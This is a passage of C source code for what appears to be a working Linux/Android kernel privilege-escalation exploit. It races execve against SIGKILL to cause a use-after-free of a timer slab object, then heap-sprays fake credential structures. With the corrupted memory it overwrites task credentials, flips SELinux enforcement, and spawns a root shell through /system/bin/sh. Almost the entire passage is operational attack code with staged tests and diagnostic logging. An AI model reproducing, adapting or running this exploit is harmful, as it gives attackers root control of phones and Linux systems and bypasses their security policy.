     * The armed timer lives in the slab object at index g_victim_idx.  The
     * freelist permutation decides at which offset inside the 8 KB slab page
     * that object sits, and only the first 4 KB of the sprayed skb frag carry
     * our payload reliably, so rotate the index until the node lands low.
     */
    g_victim_idx = 128 + (int)(rand() % (NTIMERS - 256));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(kill_p)) {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0) {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0) {
        close(ready_p[0]); close(ack_p[1]); close(tid_p[0]); close(kill_p[0]);
        g_ready_w = ready_p[1]; g_ack_r = ack_p[0]; g_tid_w = tid_p[1];
        g_kill_w = kill_p[1];
        run_target();
        _exit(115);
    }
    close(ready_p[1]); close(ack_p[0]); close(tid_p[1]); close(kill_p[1]);
    fcntl(kill_p[0], F_SETFL, fcntl(kill_p[0], F_GETFL) | O_NONBLOCK);

    ensure_pool();
    drain_pool();
    ensure_raw();

    char ch;
    if (read(ready_p[0], &ch, 1) != 1) {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    start_readers((int)T);
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid)) {
        logf("[-] plant%d exec tid not received\n", tag);
        trace_stop();
        stop_readers();
        kill(T, SIGKILL);
        g_held++;
        return;
    }

    /*
     * Capture the victim before the exec resolves.  exit_itimers() runs very
     * early in do_exit(), long before the task shows up as a zombie, so the
     * slab page is already back in the buddy allocator by the time waitid()
     * would report it.  Knowing V now lets the spray target the page and be
     * allocating while the child is still inside execve().
     */
    long n = read_cpu(g_cpu, raw, 2u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    for (int i = 0; i < c; i++) {
        if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == etid &&
            (evs[i].site & 0x1fffff) == TIMER_SITE_LOW21 &&
            evs[i].req == TIMER_REQ && evs[i].alloc == TIMER_ALLOC) {
            if (recs == 0) site0 = evs[i].site;
            if (recs == g_victim_idx) V = evs[i].ptr;
            recs++;
        }
    }
    if (!V || !site0) {
        trace_stop();
        stop_readers();
        kill(T, SIGKILL);
        logf("[-] plant%d victim not captured early (recs=%d); holding child\n",
               tag, recs);
        g_held++;
        return;
    }
    slide = site0 - STATIC_TIMER_SITE;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    {
        unsigned long long vslab = V & ~0x1fffULL;

        for (int i = 0; i < c; i++)
            if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == etid &&
                (evs[i].site & 0x1fffff) == TIMER_SITE_LOW21 &&
                evs[i].req == TIMER_REQ && evs[i].alloc == TIMER_ALLOC &&
                (evs[i].ptr & ~0x1fffULL) == vslab)
                slab_own++;
    }
    payload = malloc(SOCKBUF);
    if (!payload)
        park_forever("payload alloc failed");
    if (mode == 2) {
        size_t node_off = (size_t)((V & 0x1fff) + 0x78);
        size_t cred_off = (node_off + 0x300) & 0x1fff;
        size_t tsec_off = (node_off + 0x400) & 0x1fff;
        size_t zero_off = (node_off + 0x500) & 0x1fff;

        build_cred(payload, node_off, cred_off, tsec_off, zero_off,
                   V & ~0x1fffULL, target);
        res->cred_va = (V & ~0x1fffULL) + cred_off;
        logf("[+] plant%d fake_cred=%#llx tsec=%#llx zero=%#llx\n", tag,
               res->cred_va, (V & ~0x1fffULL) + tsec_off,
               (V & ~0x1fffULL) + zero_off);
    } else if (mode == 1) {
        build_ptr(payload, (size_t)((V & 0x1fff) + 0x78), value, target);
    } else {
        build_zero(payload, (size_t)((V & 0x1fff) + 0x78), target);
    }
    logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx recs=%d "
           "slab_own=%d/32 off=%#llx/%s\n",
           tag, V, V + 0x78, pfn, slab_pfn, slide, recs, slab_own,
           V & 0x1fff, (V & 0x1fff) < 0x1000 ? "low" : "high");

    atomic_store(&g_stop_spray, 0);
    atomic_store(&g_burst, 0);
    for (int i = 0; i < SPRAY_THREADS; i++)
        atomic_store(&g_spray_tid[i], 0);
    per = g_pool_n / SPRAY_THREADS;
    for (int i = 0; i < SPRAY_THREADS; i++) {
        args[i].payload = payload;
        args[i].sock_first = i * per;
        args[i].sock_count = per;
        args[i].cpu = 3 + i;
        args[i].idx = i;
        pthread_create(&th[i], NULL, spray_thread, &args[i]);
    }

    /*
     * The killer writes to kill_p right before queueing SIGKILL.  exec_mmap()
     * then leaves with -EINTR and do_exit() hands the slab back within
     * microseconds, so opening the burst on this notification shuts the
     * free -> reallocation window from tens of milliseconds down to a few
     * hundred microseconds, while the readers still keep exec_update_lock
     * busy until exec_mmap() has actually resolved.
     */
    t0 = now_ms();
    for (;;) {
        char kc;
        int killed = 0;

        while (read(kill_p[0], &kc, 1) > 0)
            killed = 1;
        if (killed && !atomic_load(&g_burst)) {
            atomic_store(&g_burst, 1);
            logf("[+] plant%d spray open on kill after %ldms\n",
                   tag, now_ms() - t0);
        }
        if (!zombie) {
            memset(&si, 0, sizeof(si));
            if (waitid(P_PID, (id_t)T, &si, WEXITED | WNOHANG | WNOWAIT) == 0 &&
                si.si_pid == T) {
                zombie = 1;
                t_zombie = now_ms();
                atomic_store(&g_burst, 1);
                {
                    char cpath[64], cbuf[32];
                    int cfd;
                    ssize_t cr = -1;

                    snprintf(cpath, sizeof(cpath), "/proc/%d/comm", (int)T);
                    cfd = open(cpath, O_RDONLY);
                    if (cfd >= 0) {
                        cr = read(cfd, cbuf, sizeof(cbuf) - 1);
                        close(cfd);
                    }
                    if (cr > 0) {
                        cbuf[cr] = 0;
                        if (cbuf[cr - 1] == '\n')
                            cbuf[cr - 1] = 0;
                    } else {
                        strcpy(cbuf, "?");
                    }
                    /*
                     * comm tells whether begin_new_exec() reached the
                     * exit_itimers() cleanup: "yexec" means exec_mmap() bailed
                     * with -EINTR and the stale timer node is still queued;
                     * anything else ("exe" = the /proc/self/exe basename) means
                     * the exec won the race and there is no UAF to trigger.
                     */
                    vulnerable = !strcmp(cbuf, "yexec");
                    logf("[+] plant%d zombie code=%d status=%d after %ldms comm=%s vuln=%d\n",
                           tag, si.si_code, si.si_status, t_zombie - t0, cbuf,
                           vulnerable);
                }
            }
        }
        scan_plant_trace(slab_pfn, &free_seen, &hit, &hit_gfp, raw, evs);
        if (!vulnerable) {
            /* exec succeeded: no stale node, reaping is safe and pointless */
            if (zombie || now_ms() - t0 > 8000)
                break;
        } else {
            if (hit)
                break;
            /* even without a detected hit the spray may own the page */
            if (now_ms() - t_zombie > 400)
                break;
        }
        usleep(200);
    }
    atomic_store(&g_stop_spray, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    stop_readers();
    logf("[+] plant%d free_seen=%d hit=%d gfp=%#llx\n",
           tag, free_seen, hit, hit_gfp);

    if (zombie && !vulnerable) {
        int st = 0;

        waitpid(T, &st, 0);
        logf("[+] plant%d exec ok (comm=exe); safe reap status=%#x\n", tag, st);
        goto out;
    }
    if (!zombie) {
        if (wait_zombie(T, &si)) {
            logf("[-] plant%d no zombie after burst; holding child\n", tag);
            g_held++;
            goto out;
        }
    }
    if (si.si_code != CLD_KILLED) {
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        goto out;
    }
    {
        int st = 0;

        waitpid(T, &st, 0);
        logf("[+] plant%d reaped status=%#x hit=%d\n", tag, st, hit);
    }
    res->V = V; res->A = V + 0x78; res->slab_pfn = slab_pfn; res->slide = slide;
    res->ok = 1;
out:
    free(payload);
    stop_readers();
}

/*
 * ---------------------------------------------------------------------------
 * "caps" stage: WysseTemp foundation
 *
 * Point the helper task's real_cred/cred at the global init_cred instead of a
 * fake cred in the sprayed page.  init_cred carries the full capability set
 * and a valid LSM blob that SELinux initialises with the kernel SID, so the
 * helper ends up root, with CAP_SYS_MODULE, in a context the policy trusts.
 *
 * The rbtree write also performs __rb_change_child(parent=init_cred), which
 * stores the target address into one of init_cred's leading uid words.  Those
 * are zero in init_cred, so a following zero-write restores them.
 * ---------------------------------------------------------------------------
 */
struct helper_rep {
    int magic;
    int uid, euid;
    unsigned long long cap_eff;
    char name[16];
};

static int g_wake_r = -1, g_rep_w = -1;
static int g_helper_shell;
static pid_t g_helper_pid = -1;

static unsigned long long caps_effective(void)
{
    char buf[4096];
    ssize_t n;
    int fd = open("/proc/self/status", O_RDONLY);

    if (fd < 0)
        return 0;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    {
        char *p = strstr(buf, "CapEff:");

        return p ? strtoull(p + 7, NULL, 16) : 0;
    }
}

static void helper_main(void)
{
    char c;

    pin(CPU_TRIG);
    for (;;) {
        struct helper_rep r;

        memset(&r, 0, sizeof(r));
        if (read(g_wake_r, &c, 1) != 1)
            _exit(1);
        r.magic = HELPER_MAGIC;
        r.uid = (int)getuid();
        r.euid = (int)geteuid();
        r.cap_eff = caps_effective();
        (void)prctl(PR_GET_NAME, r.name, 0, 0);
        if (write(g_rep_w, &r, sizeof(r)) != (ssize_t)sizeof(r))
            _exit(1);
        logf("[helper] uid=%d euid=%d cap_eff=%#llx name=%.16s\n", r.uid, r.euid,
               r.cap_eff, r.name);
        if (c == 'X')
            break;
    }

    /*
     * fork() unifies cred and real_cred (copy_creds assigns both to the same
     * object), so the child can exec without tripping commit_creds().
     */
    if (g_helper_shell) {
        pid_t p = fork();

        if (p == 0) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };
            char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

            execve("/system/bin/sh", av, ep);
            _exit(1);
        }
        if (p > 0)
            waitpid(p, NULL, 0);
    }
    _exit(0);
}

static unsigned long long leak_task(int *out_wake, int *out_rep,
                                    unsigned char *raw, struct ev *evs)
{
    int wake[2], rep[2];
    unsigned long long th = 0;
    int self = (int)syscall(SYS_gettid);
    long n;
    int c;

    if (pipe(wake) || pipe(rep))
        return 0;
    trace_start();
    pid_t h = fork();
    if (h == 0) {
        close(wake[1]); close(rep[0]);
        g_wake_r = wake[0];
        g_rep_w = rep[1];
        helper_main();
    }
    if (h < 0) {
        trace_stop();
        return 0;
    }
    g_helper_pid = h;
    usleep(2000);
    trace_stop();
    close(wake[0]);
    close(rep[1]);
    *out_wake = wake[1];
    *out_rep = rep[0];

    n = read_cpu(g_cpu, raw, 4u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    for (int i = 0; i < c; i++)
        if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == self &&
            (evs[i].site & 0x1fffff) == TASK_SITE_LOW21) {
            th = evs[i].ptr;
            logf("[task] match site=%#llx ptr=%#llx req=%#llx alloc=%#llx\\n",
                   evs[i].site, evs[i].ptr, evs[i].req, evs[i].alloc);
        }
    logf("[task] helper=%d tid=%d TH=%#llx recs=%d\n", (int)h, self, th, c);
    return th;
}

static int stage_caps(unsigned char *raw, struct ev *evs, int shell_mode)
{
    struct plant_res r;
    struct helper_rep rep;
    int wake_w = -1, rep_r = -1;
    unsigned long long th;
    int ok = 0;

    ensure_pool();
    ensure_raw();
    g_keep_pool = 1;
    g_helper_shell = shell_mode;

    th = leak_task(&wake_w, &rep_r, raw, evs);
    if (!th) {
        logf("[-] task leak failed\n");
        return 1;
    }
    logf("[+] helper task=%#llx cred field=%#llx\n", th, th + TASK_CRED_OFF);

    for (int round = 0; round < 8 && !ok; round++) {
        unsigned long long cred_va;

        /* 1: helper->cred = fake cred in the sprayed page. */
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 2 && !r.ok; a++) {
            logf("[+] round %d: cred plant attempt %d/2\n", round + 1, a + 1);
            run_plant(th + TASK_CRED_OFF, 11, 2, 0, &r, raw, evs);
        }
        if (!r.ok) {
            logf("[-] round %d: no burst hit\n", round + 1);
            continue;
        }
        cred_va = r.cred_va;

        /*
         * The pointer write also does __rb_change_child(), which stores the
         * target into fake_cred+0x18 (egid/fsuid), and cred->usage carries the
         * high half of the scratch pointer into uid.  Two zero writes repair
         * both; zero writes cannot fail structurally, only by missing the
         * slab page, so repeat them.
         */
        /* uid stays the high half of the scratch pointer; capabilities
         * and euid are what matters for finit_module().  No repairs: each
         * one would cost another full -EINTR race. */

        logf("[+] round %d: waking helper\n", round + 1);
        if (write(wake_w, "W", 1) != 1)
            break;

        memset(&rep, 0, sizeof(rep));
        {
            struct pollfd pf = { .fd = rep_r, .events = POLLIN };

            if (poll(&pf, 1, 5000) <= 0 ||
                read(rep_r, &rep, sizeof(rep)) != (ssize_t)sizeof(rep) ||
                rep.magic != HELPER_MAGIC) {
                logf("[!] round %d: helper report missing\n", round + 1);
                break;
            }
        }
        logf("[+] round %d: helper uid=%d euid=%d cap_eff=%#llx\n",
               round + 1, rep.uid, rep.euid, rep.cap_eff);
        if (rep.cap_eff & CAP_SYS_MODULE_BIT)
            ok = 1;
    }

    if (ok) {
        logf("[+] CAPS_OK\n");
        if (write(wake_w, "X", 1) != 1)
            logf("[!] wake write failed\n");
        /* Keep the spray sockets (and the fake cred page) alive. */
        if (g_helper_pid > 0)
            waitpid(g_helper_pid, NULL, 0);
        if (g_held)
            park_forever("caps ok; missed plants hold zombies");
    } else {
        logf("[-] helper did not get caps\n");
        close(wake_w);
        close(rep_r);
        if (g_held)
            park_forever("caps missed; zombies held");
        return 1;
    }
    close(wake_w);
    close(rep_r);
    return ok ? 0 : 1;
}


/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw, struct ev *evs,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go[2], st[2];
        pid_t p;
        long n;
        int c, hello = 0;
        unsigned long long R = 0, site = 0;

        if (pipe(go) || pipe(st))
            return 0;
        p = fork();
        if (p == 0) {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                                     (char *)(shell_mode ? "shell" : "verify"), NULL };
                char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0) {
            close(go[0]); close(go[1]); close(st[0]); close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        trace_start();
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        for (int i = 0; i < c; i++) {
            if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == (int)p &&
                evs[i].req == CRED_REQ && evs[i].alloc == CRED_ALLOC &&
                (evs[i].site & 0x1fffff) == CRED_SITE_LOW21) {
                R = evs[i].ptr;
                site = evs[i].site;
                break;
            }
        }
        if (R) {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                logf("[cred] attempt=%d child=%d R=%#llx site=%#llx "
                       "site_low=%#llx recs=%d\n",
                       attempt, p, R, site, site & 0x1fffff, c);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d failed\n",
               attempt, p, R, hello, c);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(int shell_mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    for (;;) {
        if (read(3, &ch, 1) != 1)
            _exit(131);
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
        if (rep.uid == 0)
            break;
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        logf("[-] child uid is not 0: retrying\n");
    }
    close(3);

    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
           rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0) {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

        if (shell_mode) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };

            execve("/system/bin/sh", av, envp);
        } else {
            char *const av[] = { (char *)"sh", (char *)"-c",
                (char *)"id; cat /proc/self/attr/current; "
                        "echo --- pstore ---; ls -l /sys/fs/pstore 2>&1; "
                        "for f in /sys/fs/pstore/*; do echo == $f; "
                        "tail -120 $f 2>&1; done; "
                        "echo ROOT_SHELL_OK", NULL };

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

static int stage_tasktest(unsigned char *raw, struct ev *evs)
{
    struct plant_res r;
    struct helper_rep rep;
    int wake_w = -1, rep_r = -1;
    unsigned long long th;

    ensure_pool();
    ensure_raw();
    th = leak_task(&wake_w, &rep_r, raw, evs);
    if (!th)
        return 1;

    /* Zero task->comm (+0x7a8) and ask the helper for its name after each. */
    for (int a = 0; a < 8; a++) {
        struct pollfd pf = { .fd = rep_r, .events = POLLIN };

        memset(&r, 0, sizeof(r));
        logf("[tasktest] plant attempt %d/8\n", a + 1);
        run_plant(th + 0x7a8, 90 + a, 0, 0, &r, raw, evs);
        if (write(wake_w, "W", 1) != 1)
            break;
        memset(&rep, 0, sizeof(rep));
        if (poll(&pf, 1, 5000) <= 0 ||
            read(rep_r, &rep, sizeof(rep)) != (ssize_t)sizeof(rep))
            break;
        logf("[tasktest] TH=%#llx comm='%.16s' uid=%d hit=%d\n",
               th, rep.name, rep.uid, r.ok);
        if (rep.name[0] == 0) {
            logf("[tasktest] TASK_WRITE_OK\n");
            write(wake_w, "X", 1);
            if (g_held)
                park_forever("tasktest ok; missed plants hold zombies");
            return 0;
        }
    }
    logf("[tasktest] TASK_WRITE_MISSED\n");
    write(wake_w, "X", 1);
    if (g_held)
        park_forever("tasktest missed; zombies held");
    return 1;
}

static int stage_ptrtest(unsigned char *raw, struct ev *evs)
{
    struct plant_res r;
    struct helper_rep rep;
    int wake_w = -1, rep_r = -1;
    unsigned long long th;

    ensure_pool();
    ensure_raw();
    th = leak_task(&wake_w, &rep_r, raw, evs);
    if (!th)
        return 1;

    /* Pointer write of a fake cred into task->comm: same rbtree chain as the
     * caps plant, but the target field is harmless. */
    memset(&r, 0, sizeof(r));
    logf("[ptrtest] fake-cred pointer plant -> comm\n");
    run_plant(th + 0x7a8, 95, 2, 0, &r, raw, evs);
    logf("[ptrtest] plant done ok=%d\n", r.ok);

    if (write(wake_w, "W", 1) != 1)
        return 1;
    memset(&rep, 0, sizeof(rep));
    {
        struct pollfd pf = { .fd = rep_r, .events = POLLIN };

        if (poll(&pf, 1, 5000) <= 0 ||
            read(rep_r, &rep, sizeof(rep)) != (ssize_t)sizeof(rep))
            return 1;
    }
    logf("[ptrtest] survived, comm='%.16s' uid=%d\n", rep.name, rep.uid);
    logf("[ptrtest] PTRTEST_DONE\n");
    write(wake_w, "X", 1);
    if (g_held)
        park_forever("ptrtest done; zombies held");
    return 0;
}

static int read_enforce(void)
{
    char buf[16];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    return atoi(buf);
}

static int stage_seltest(unsigned char *raw, struct ev *evs)
{
    struct plant_res r;
    unsigned long long addr = cve98260_active_profile->selinux_state + g_slide;
    int before = read_enforce();
    int after;

    ensure_pool();
    ensure_raw();
    logf("[seltest] selinux_state=%#llx enforce_before=%d\n", addr, before);

    for (int a = 0; a < 12; a++) {
        logf("[seltest] plant attempt %d/12\n", a + 1);
        memset(&r, 0, sizeof(r));
        run_plant(addr, 80, 0, 0, &r, raw, evs);
        if (read_enforce() == 0)
            break;
    }
    after = read_enforce();
    logf("[seltest] enforce_after=%d %s\n", after,
           after == 0 ? "SEL_WRITE_OK" : "SEL_WRITE_MISSED");
    return 0;
}

static int stage_sendtest(unsigned char *raw, struct ev *evs)
{
    int sv[2];
    int snd = 16 << 20;
    unsigned char *buf = malloc(SOCKBUF);
    long n;
    int c;

    if (!buf)
        return 1;
    memset(buf, 0x41, SOCKBUF);
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv))
        return 1;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));

    ensure_raw();
    trace_start();
    for (int k = 0; k < 3; k++) {
        if (write(sv[0], buf, SOCKBUF) != SOCKBUF)
            logf("[sendtest] short write\n");
        usleep(1000);
    }
    trace_stop();

    n = read_cpu(g_cpu, raw, 8u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    logf("[sendtest] pid=%d events=%d\n", getpid(), c);
    {
        int ord1 = 0, km4k = 0, km8k = 0, kmother = 0;
        unsigned long long reqs[16] = {0};
        int nreq = 0;

        for (int i = 0; i < c; i++) {
            if (evs[i].pid != getpid())
                continue;
            if (evs[i].type == 262 && evs[i].order == 1) ord1++;
            if (evs[i].type == 255) {
                if (evs[i].req == 0x1000) km4k++;
                else if (evs[i].req == 0x2000) km8k++;
                else kmother++;
                if (nreq < 16) reqs[nreq++] = evs[i].req;
            }
            logf("[sendtest] type=%u site=%#llx pr=%#llx req=%#llx alloc=%#llx "
                   "order=%u pfn=%#llx\n",
                   evs[i].type, evs[i].site, evs[i].ptr, evs[i].req, evs[i].alloc,
                   evs[i].order, evs[i].pfn);
        }
        logf("[sendtest] order1=%d km4k=%d km8k=%d kmother=%d reqs=%#llx,%#llx,%#llx\n",
               ord1, km4k, km8k, kmother, reqs[0], reqs[1], reqs[2]);
    }
    close(sv[0]);
    close(sv[1]);
    free(buf);
    logf("[sendtest] done\n");
    return 0;
}

static int stage_credtest(unsigned char *raw, struct ev *evs)
{
    struct plant_res r;
    unsigned long long R = 0;
    int self = (int)syscall(SYS_gettid);
    long n;
    int c;

    ensure_pool();
    ensure_raw();
    trace_start();
    (void)setresuid(getuid(), getuid(), getuid());
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 8u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    for (int i = 0; i < c; i++) {
        if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == self &&
            (evs[i].site & 0x1fffff) == CRED_SITE_LOW21 &&
            evs[i].req == CRED_REQ && evs[i].alloc == CRED_ALLOC)
            R = evs[i].ptr;
        if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == self && i < 40)
            logf("[credtest] ev site=%#llx low=%#llx ptr=%#llx req=%#llx alloc=%#llx\n",
                   evs[i].site, evs[i].site & 0x1fffff, evs[i].ptr, evs[i].req,
                   evs[i].alloc);
    }
    logf("[credtest] self cred=%#llx uid_before=%d\n", R, getuid());
    if (!R)
        return 1;

    for (int a = 0; a < 8; a++) {
        memset(&r, 0, sizeof(r));
        logf("[credtest] plant attempt %d/8\n", a + 1);
        run_plant(R + CRED_UID_OFF, 70, 0, 0, &r, raw, evs);
        if (getuid() == 0 || geteuid() == 0)
            break;
    }
    logf("[credtest] uid_after=%d euid_after=%d %s\n", getuid(), geteuid(),
           getuid() == 0 ? "CRED_WRITE_OK" : "CRED_WRITE_MISSED");
    return 0;
}

static int uid0_worker_main(int argc, char **argv)
{
    unsigned char *raw;
    struct ev *evs;
    int shell_mode = 0, leak_only = 0, probe_ids = 0, page_test = 0, caps_mode = 0;
    int tasktest = 0, seltest = 0, sendtest = 0, credtest = 0, ptrtest = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 && !strcmp(argv[2], "shell"));

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "--probe-ids"))
        probe_ids = 1;
    if (argc > 1 && !strcmp(argv[1], "pagelifetime"))
        page_test = 1;
    if (argc > 1 && !strcmp(argv[1], "caps")) {
        caps_mode = 1;
        if (argc > 2 && !strcmp(argv[2], "shell"))
            shell_mode = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "tasktest"))
        tasktest = 1;
    if (argc > 1 && !strcmp(argv[1], "sendtest"))
        sendtest = 1;
    if (argc > 1 && !strcmp(argv[1], "credtest"))
        credtest = 1;
    if (argc > 1 && !strcmp(argv[1], "ptrtest"))
        ptrtest = 1;
    if (argc > 1 && !strcmp(argv[1], "seltest"))
        seltest = 1;

    raw = malloc(48u << 20);
    evs = malloc(sizeof(*evs) * 400000);
    if (!raw || !evs) return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu")) g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        int pc = vuln_precheck("uid0", argc, argv, 1, 0);
        if (pc == CVE98260_PRECHECK_EXIT_OK)
            return 0;
        if (pc != 0)
            return 2;
    }
    if (!cve98260_active_profile) {
        printf("[-] no matching kernel profile\n");
        return 2;
    }

    pin(g_cpu);
    if (probe_ids) {
        int ok = cve98260_trace_ids_init(g_cpu, 1, 1);

        logf("[trace-ids] probe %s\n", ok == 0 ? "ok" : "failed");
        return ok == 0 ? 0 : 1;
    }
    if (cve98260_trace_ids_init(g_cpu, leak_only, 0) != 0) {
        logf("[-] trace event id probe failed\n");
        return 1;
    }
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    setup_trace_buffer();
    kick_rss();
    usleep(50000);

    /*
     * Hold a full cache's worth of k_itimer objects before calibration so the
     * calibration and target allocations come from freshly allocated slab
     * pages (the cache keeps freed objects from earlier runs otherwise).
     */
    prefill_timers(PREFILL_TIMERS);
    g_base = calibrate_base(raw, evs);
    if (!g_base) { logf("[-] base calibration failed\n"); return 1; }
    if (page_test)
        return page_lifetime_test(raw, evs);
    if (tasktest)
        return stage_tasktest(raw, evs);
    if (ptrtest)
        return stage_ptrtest(raw, evs);
    if (credtest)
        return stage_credtest(raw, evs);
    if (sendtest)
        return stage_sendtest(raw, evs);
    if (seltest)
        return stage_seltest(raw, evs);
    if (caps_mode)
        return stage_caps(raw, evs, shell_mode);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, shell_mode);
    if (!R) { logf("[-] cred leak failed\n"); return 1; }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only) {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    ensure_pool();
    ensure_raw();

    {
        int ok = 0;

        for (int a = 0; a < 6 && !ok; a++) {
            struct plant_res r;

            memset(&r, 0, sizeof(r));
            logf("[+] plant attempt %d/6\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, 0, &r, raw, evs);
            if (!r.ok) {
                logf("[-] attempt %d: no burst hit\n", a + 1);
                continue;
            }
            if (write(go_fd, "A", 1) != 1)
                break;
            {
                struct child_report rep;
                struct pollfd pf = { .fd = st_fd, .events = POLLIN };
                ssize_t rn = -1;

                memset(&rep, 0, sizeof(rep));
                if (poll(&pf, 1, 5000) > 0)
                    rn = read(st_fd, &rep, sizeof(rep));
                if (rn != (ssize_t)sizeof(rep) || rep.magic != CHILD_MAGIC) {
                    logf("[!] attempt %d: no child report\n", a + 1);
                    break;
                }
                logf("[+] attempt %d: child uid=%d euid=%d\n",
                       a + 1, rep.uid, rep.euid);
                if (rep.uid == 0)
                    ok = 1;
            }
        }
        if (!ok) {
            logf("[-] cred write never landed\n");
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
            if (g_held)
                park_forever("failed plants left zombies behind");
            return 1;
        }
    }
    close(go_fd);

    {
        struct child_report rep;
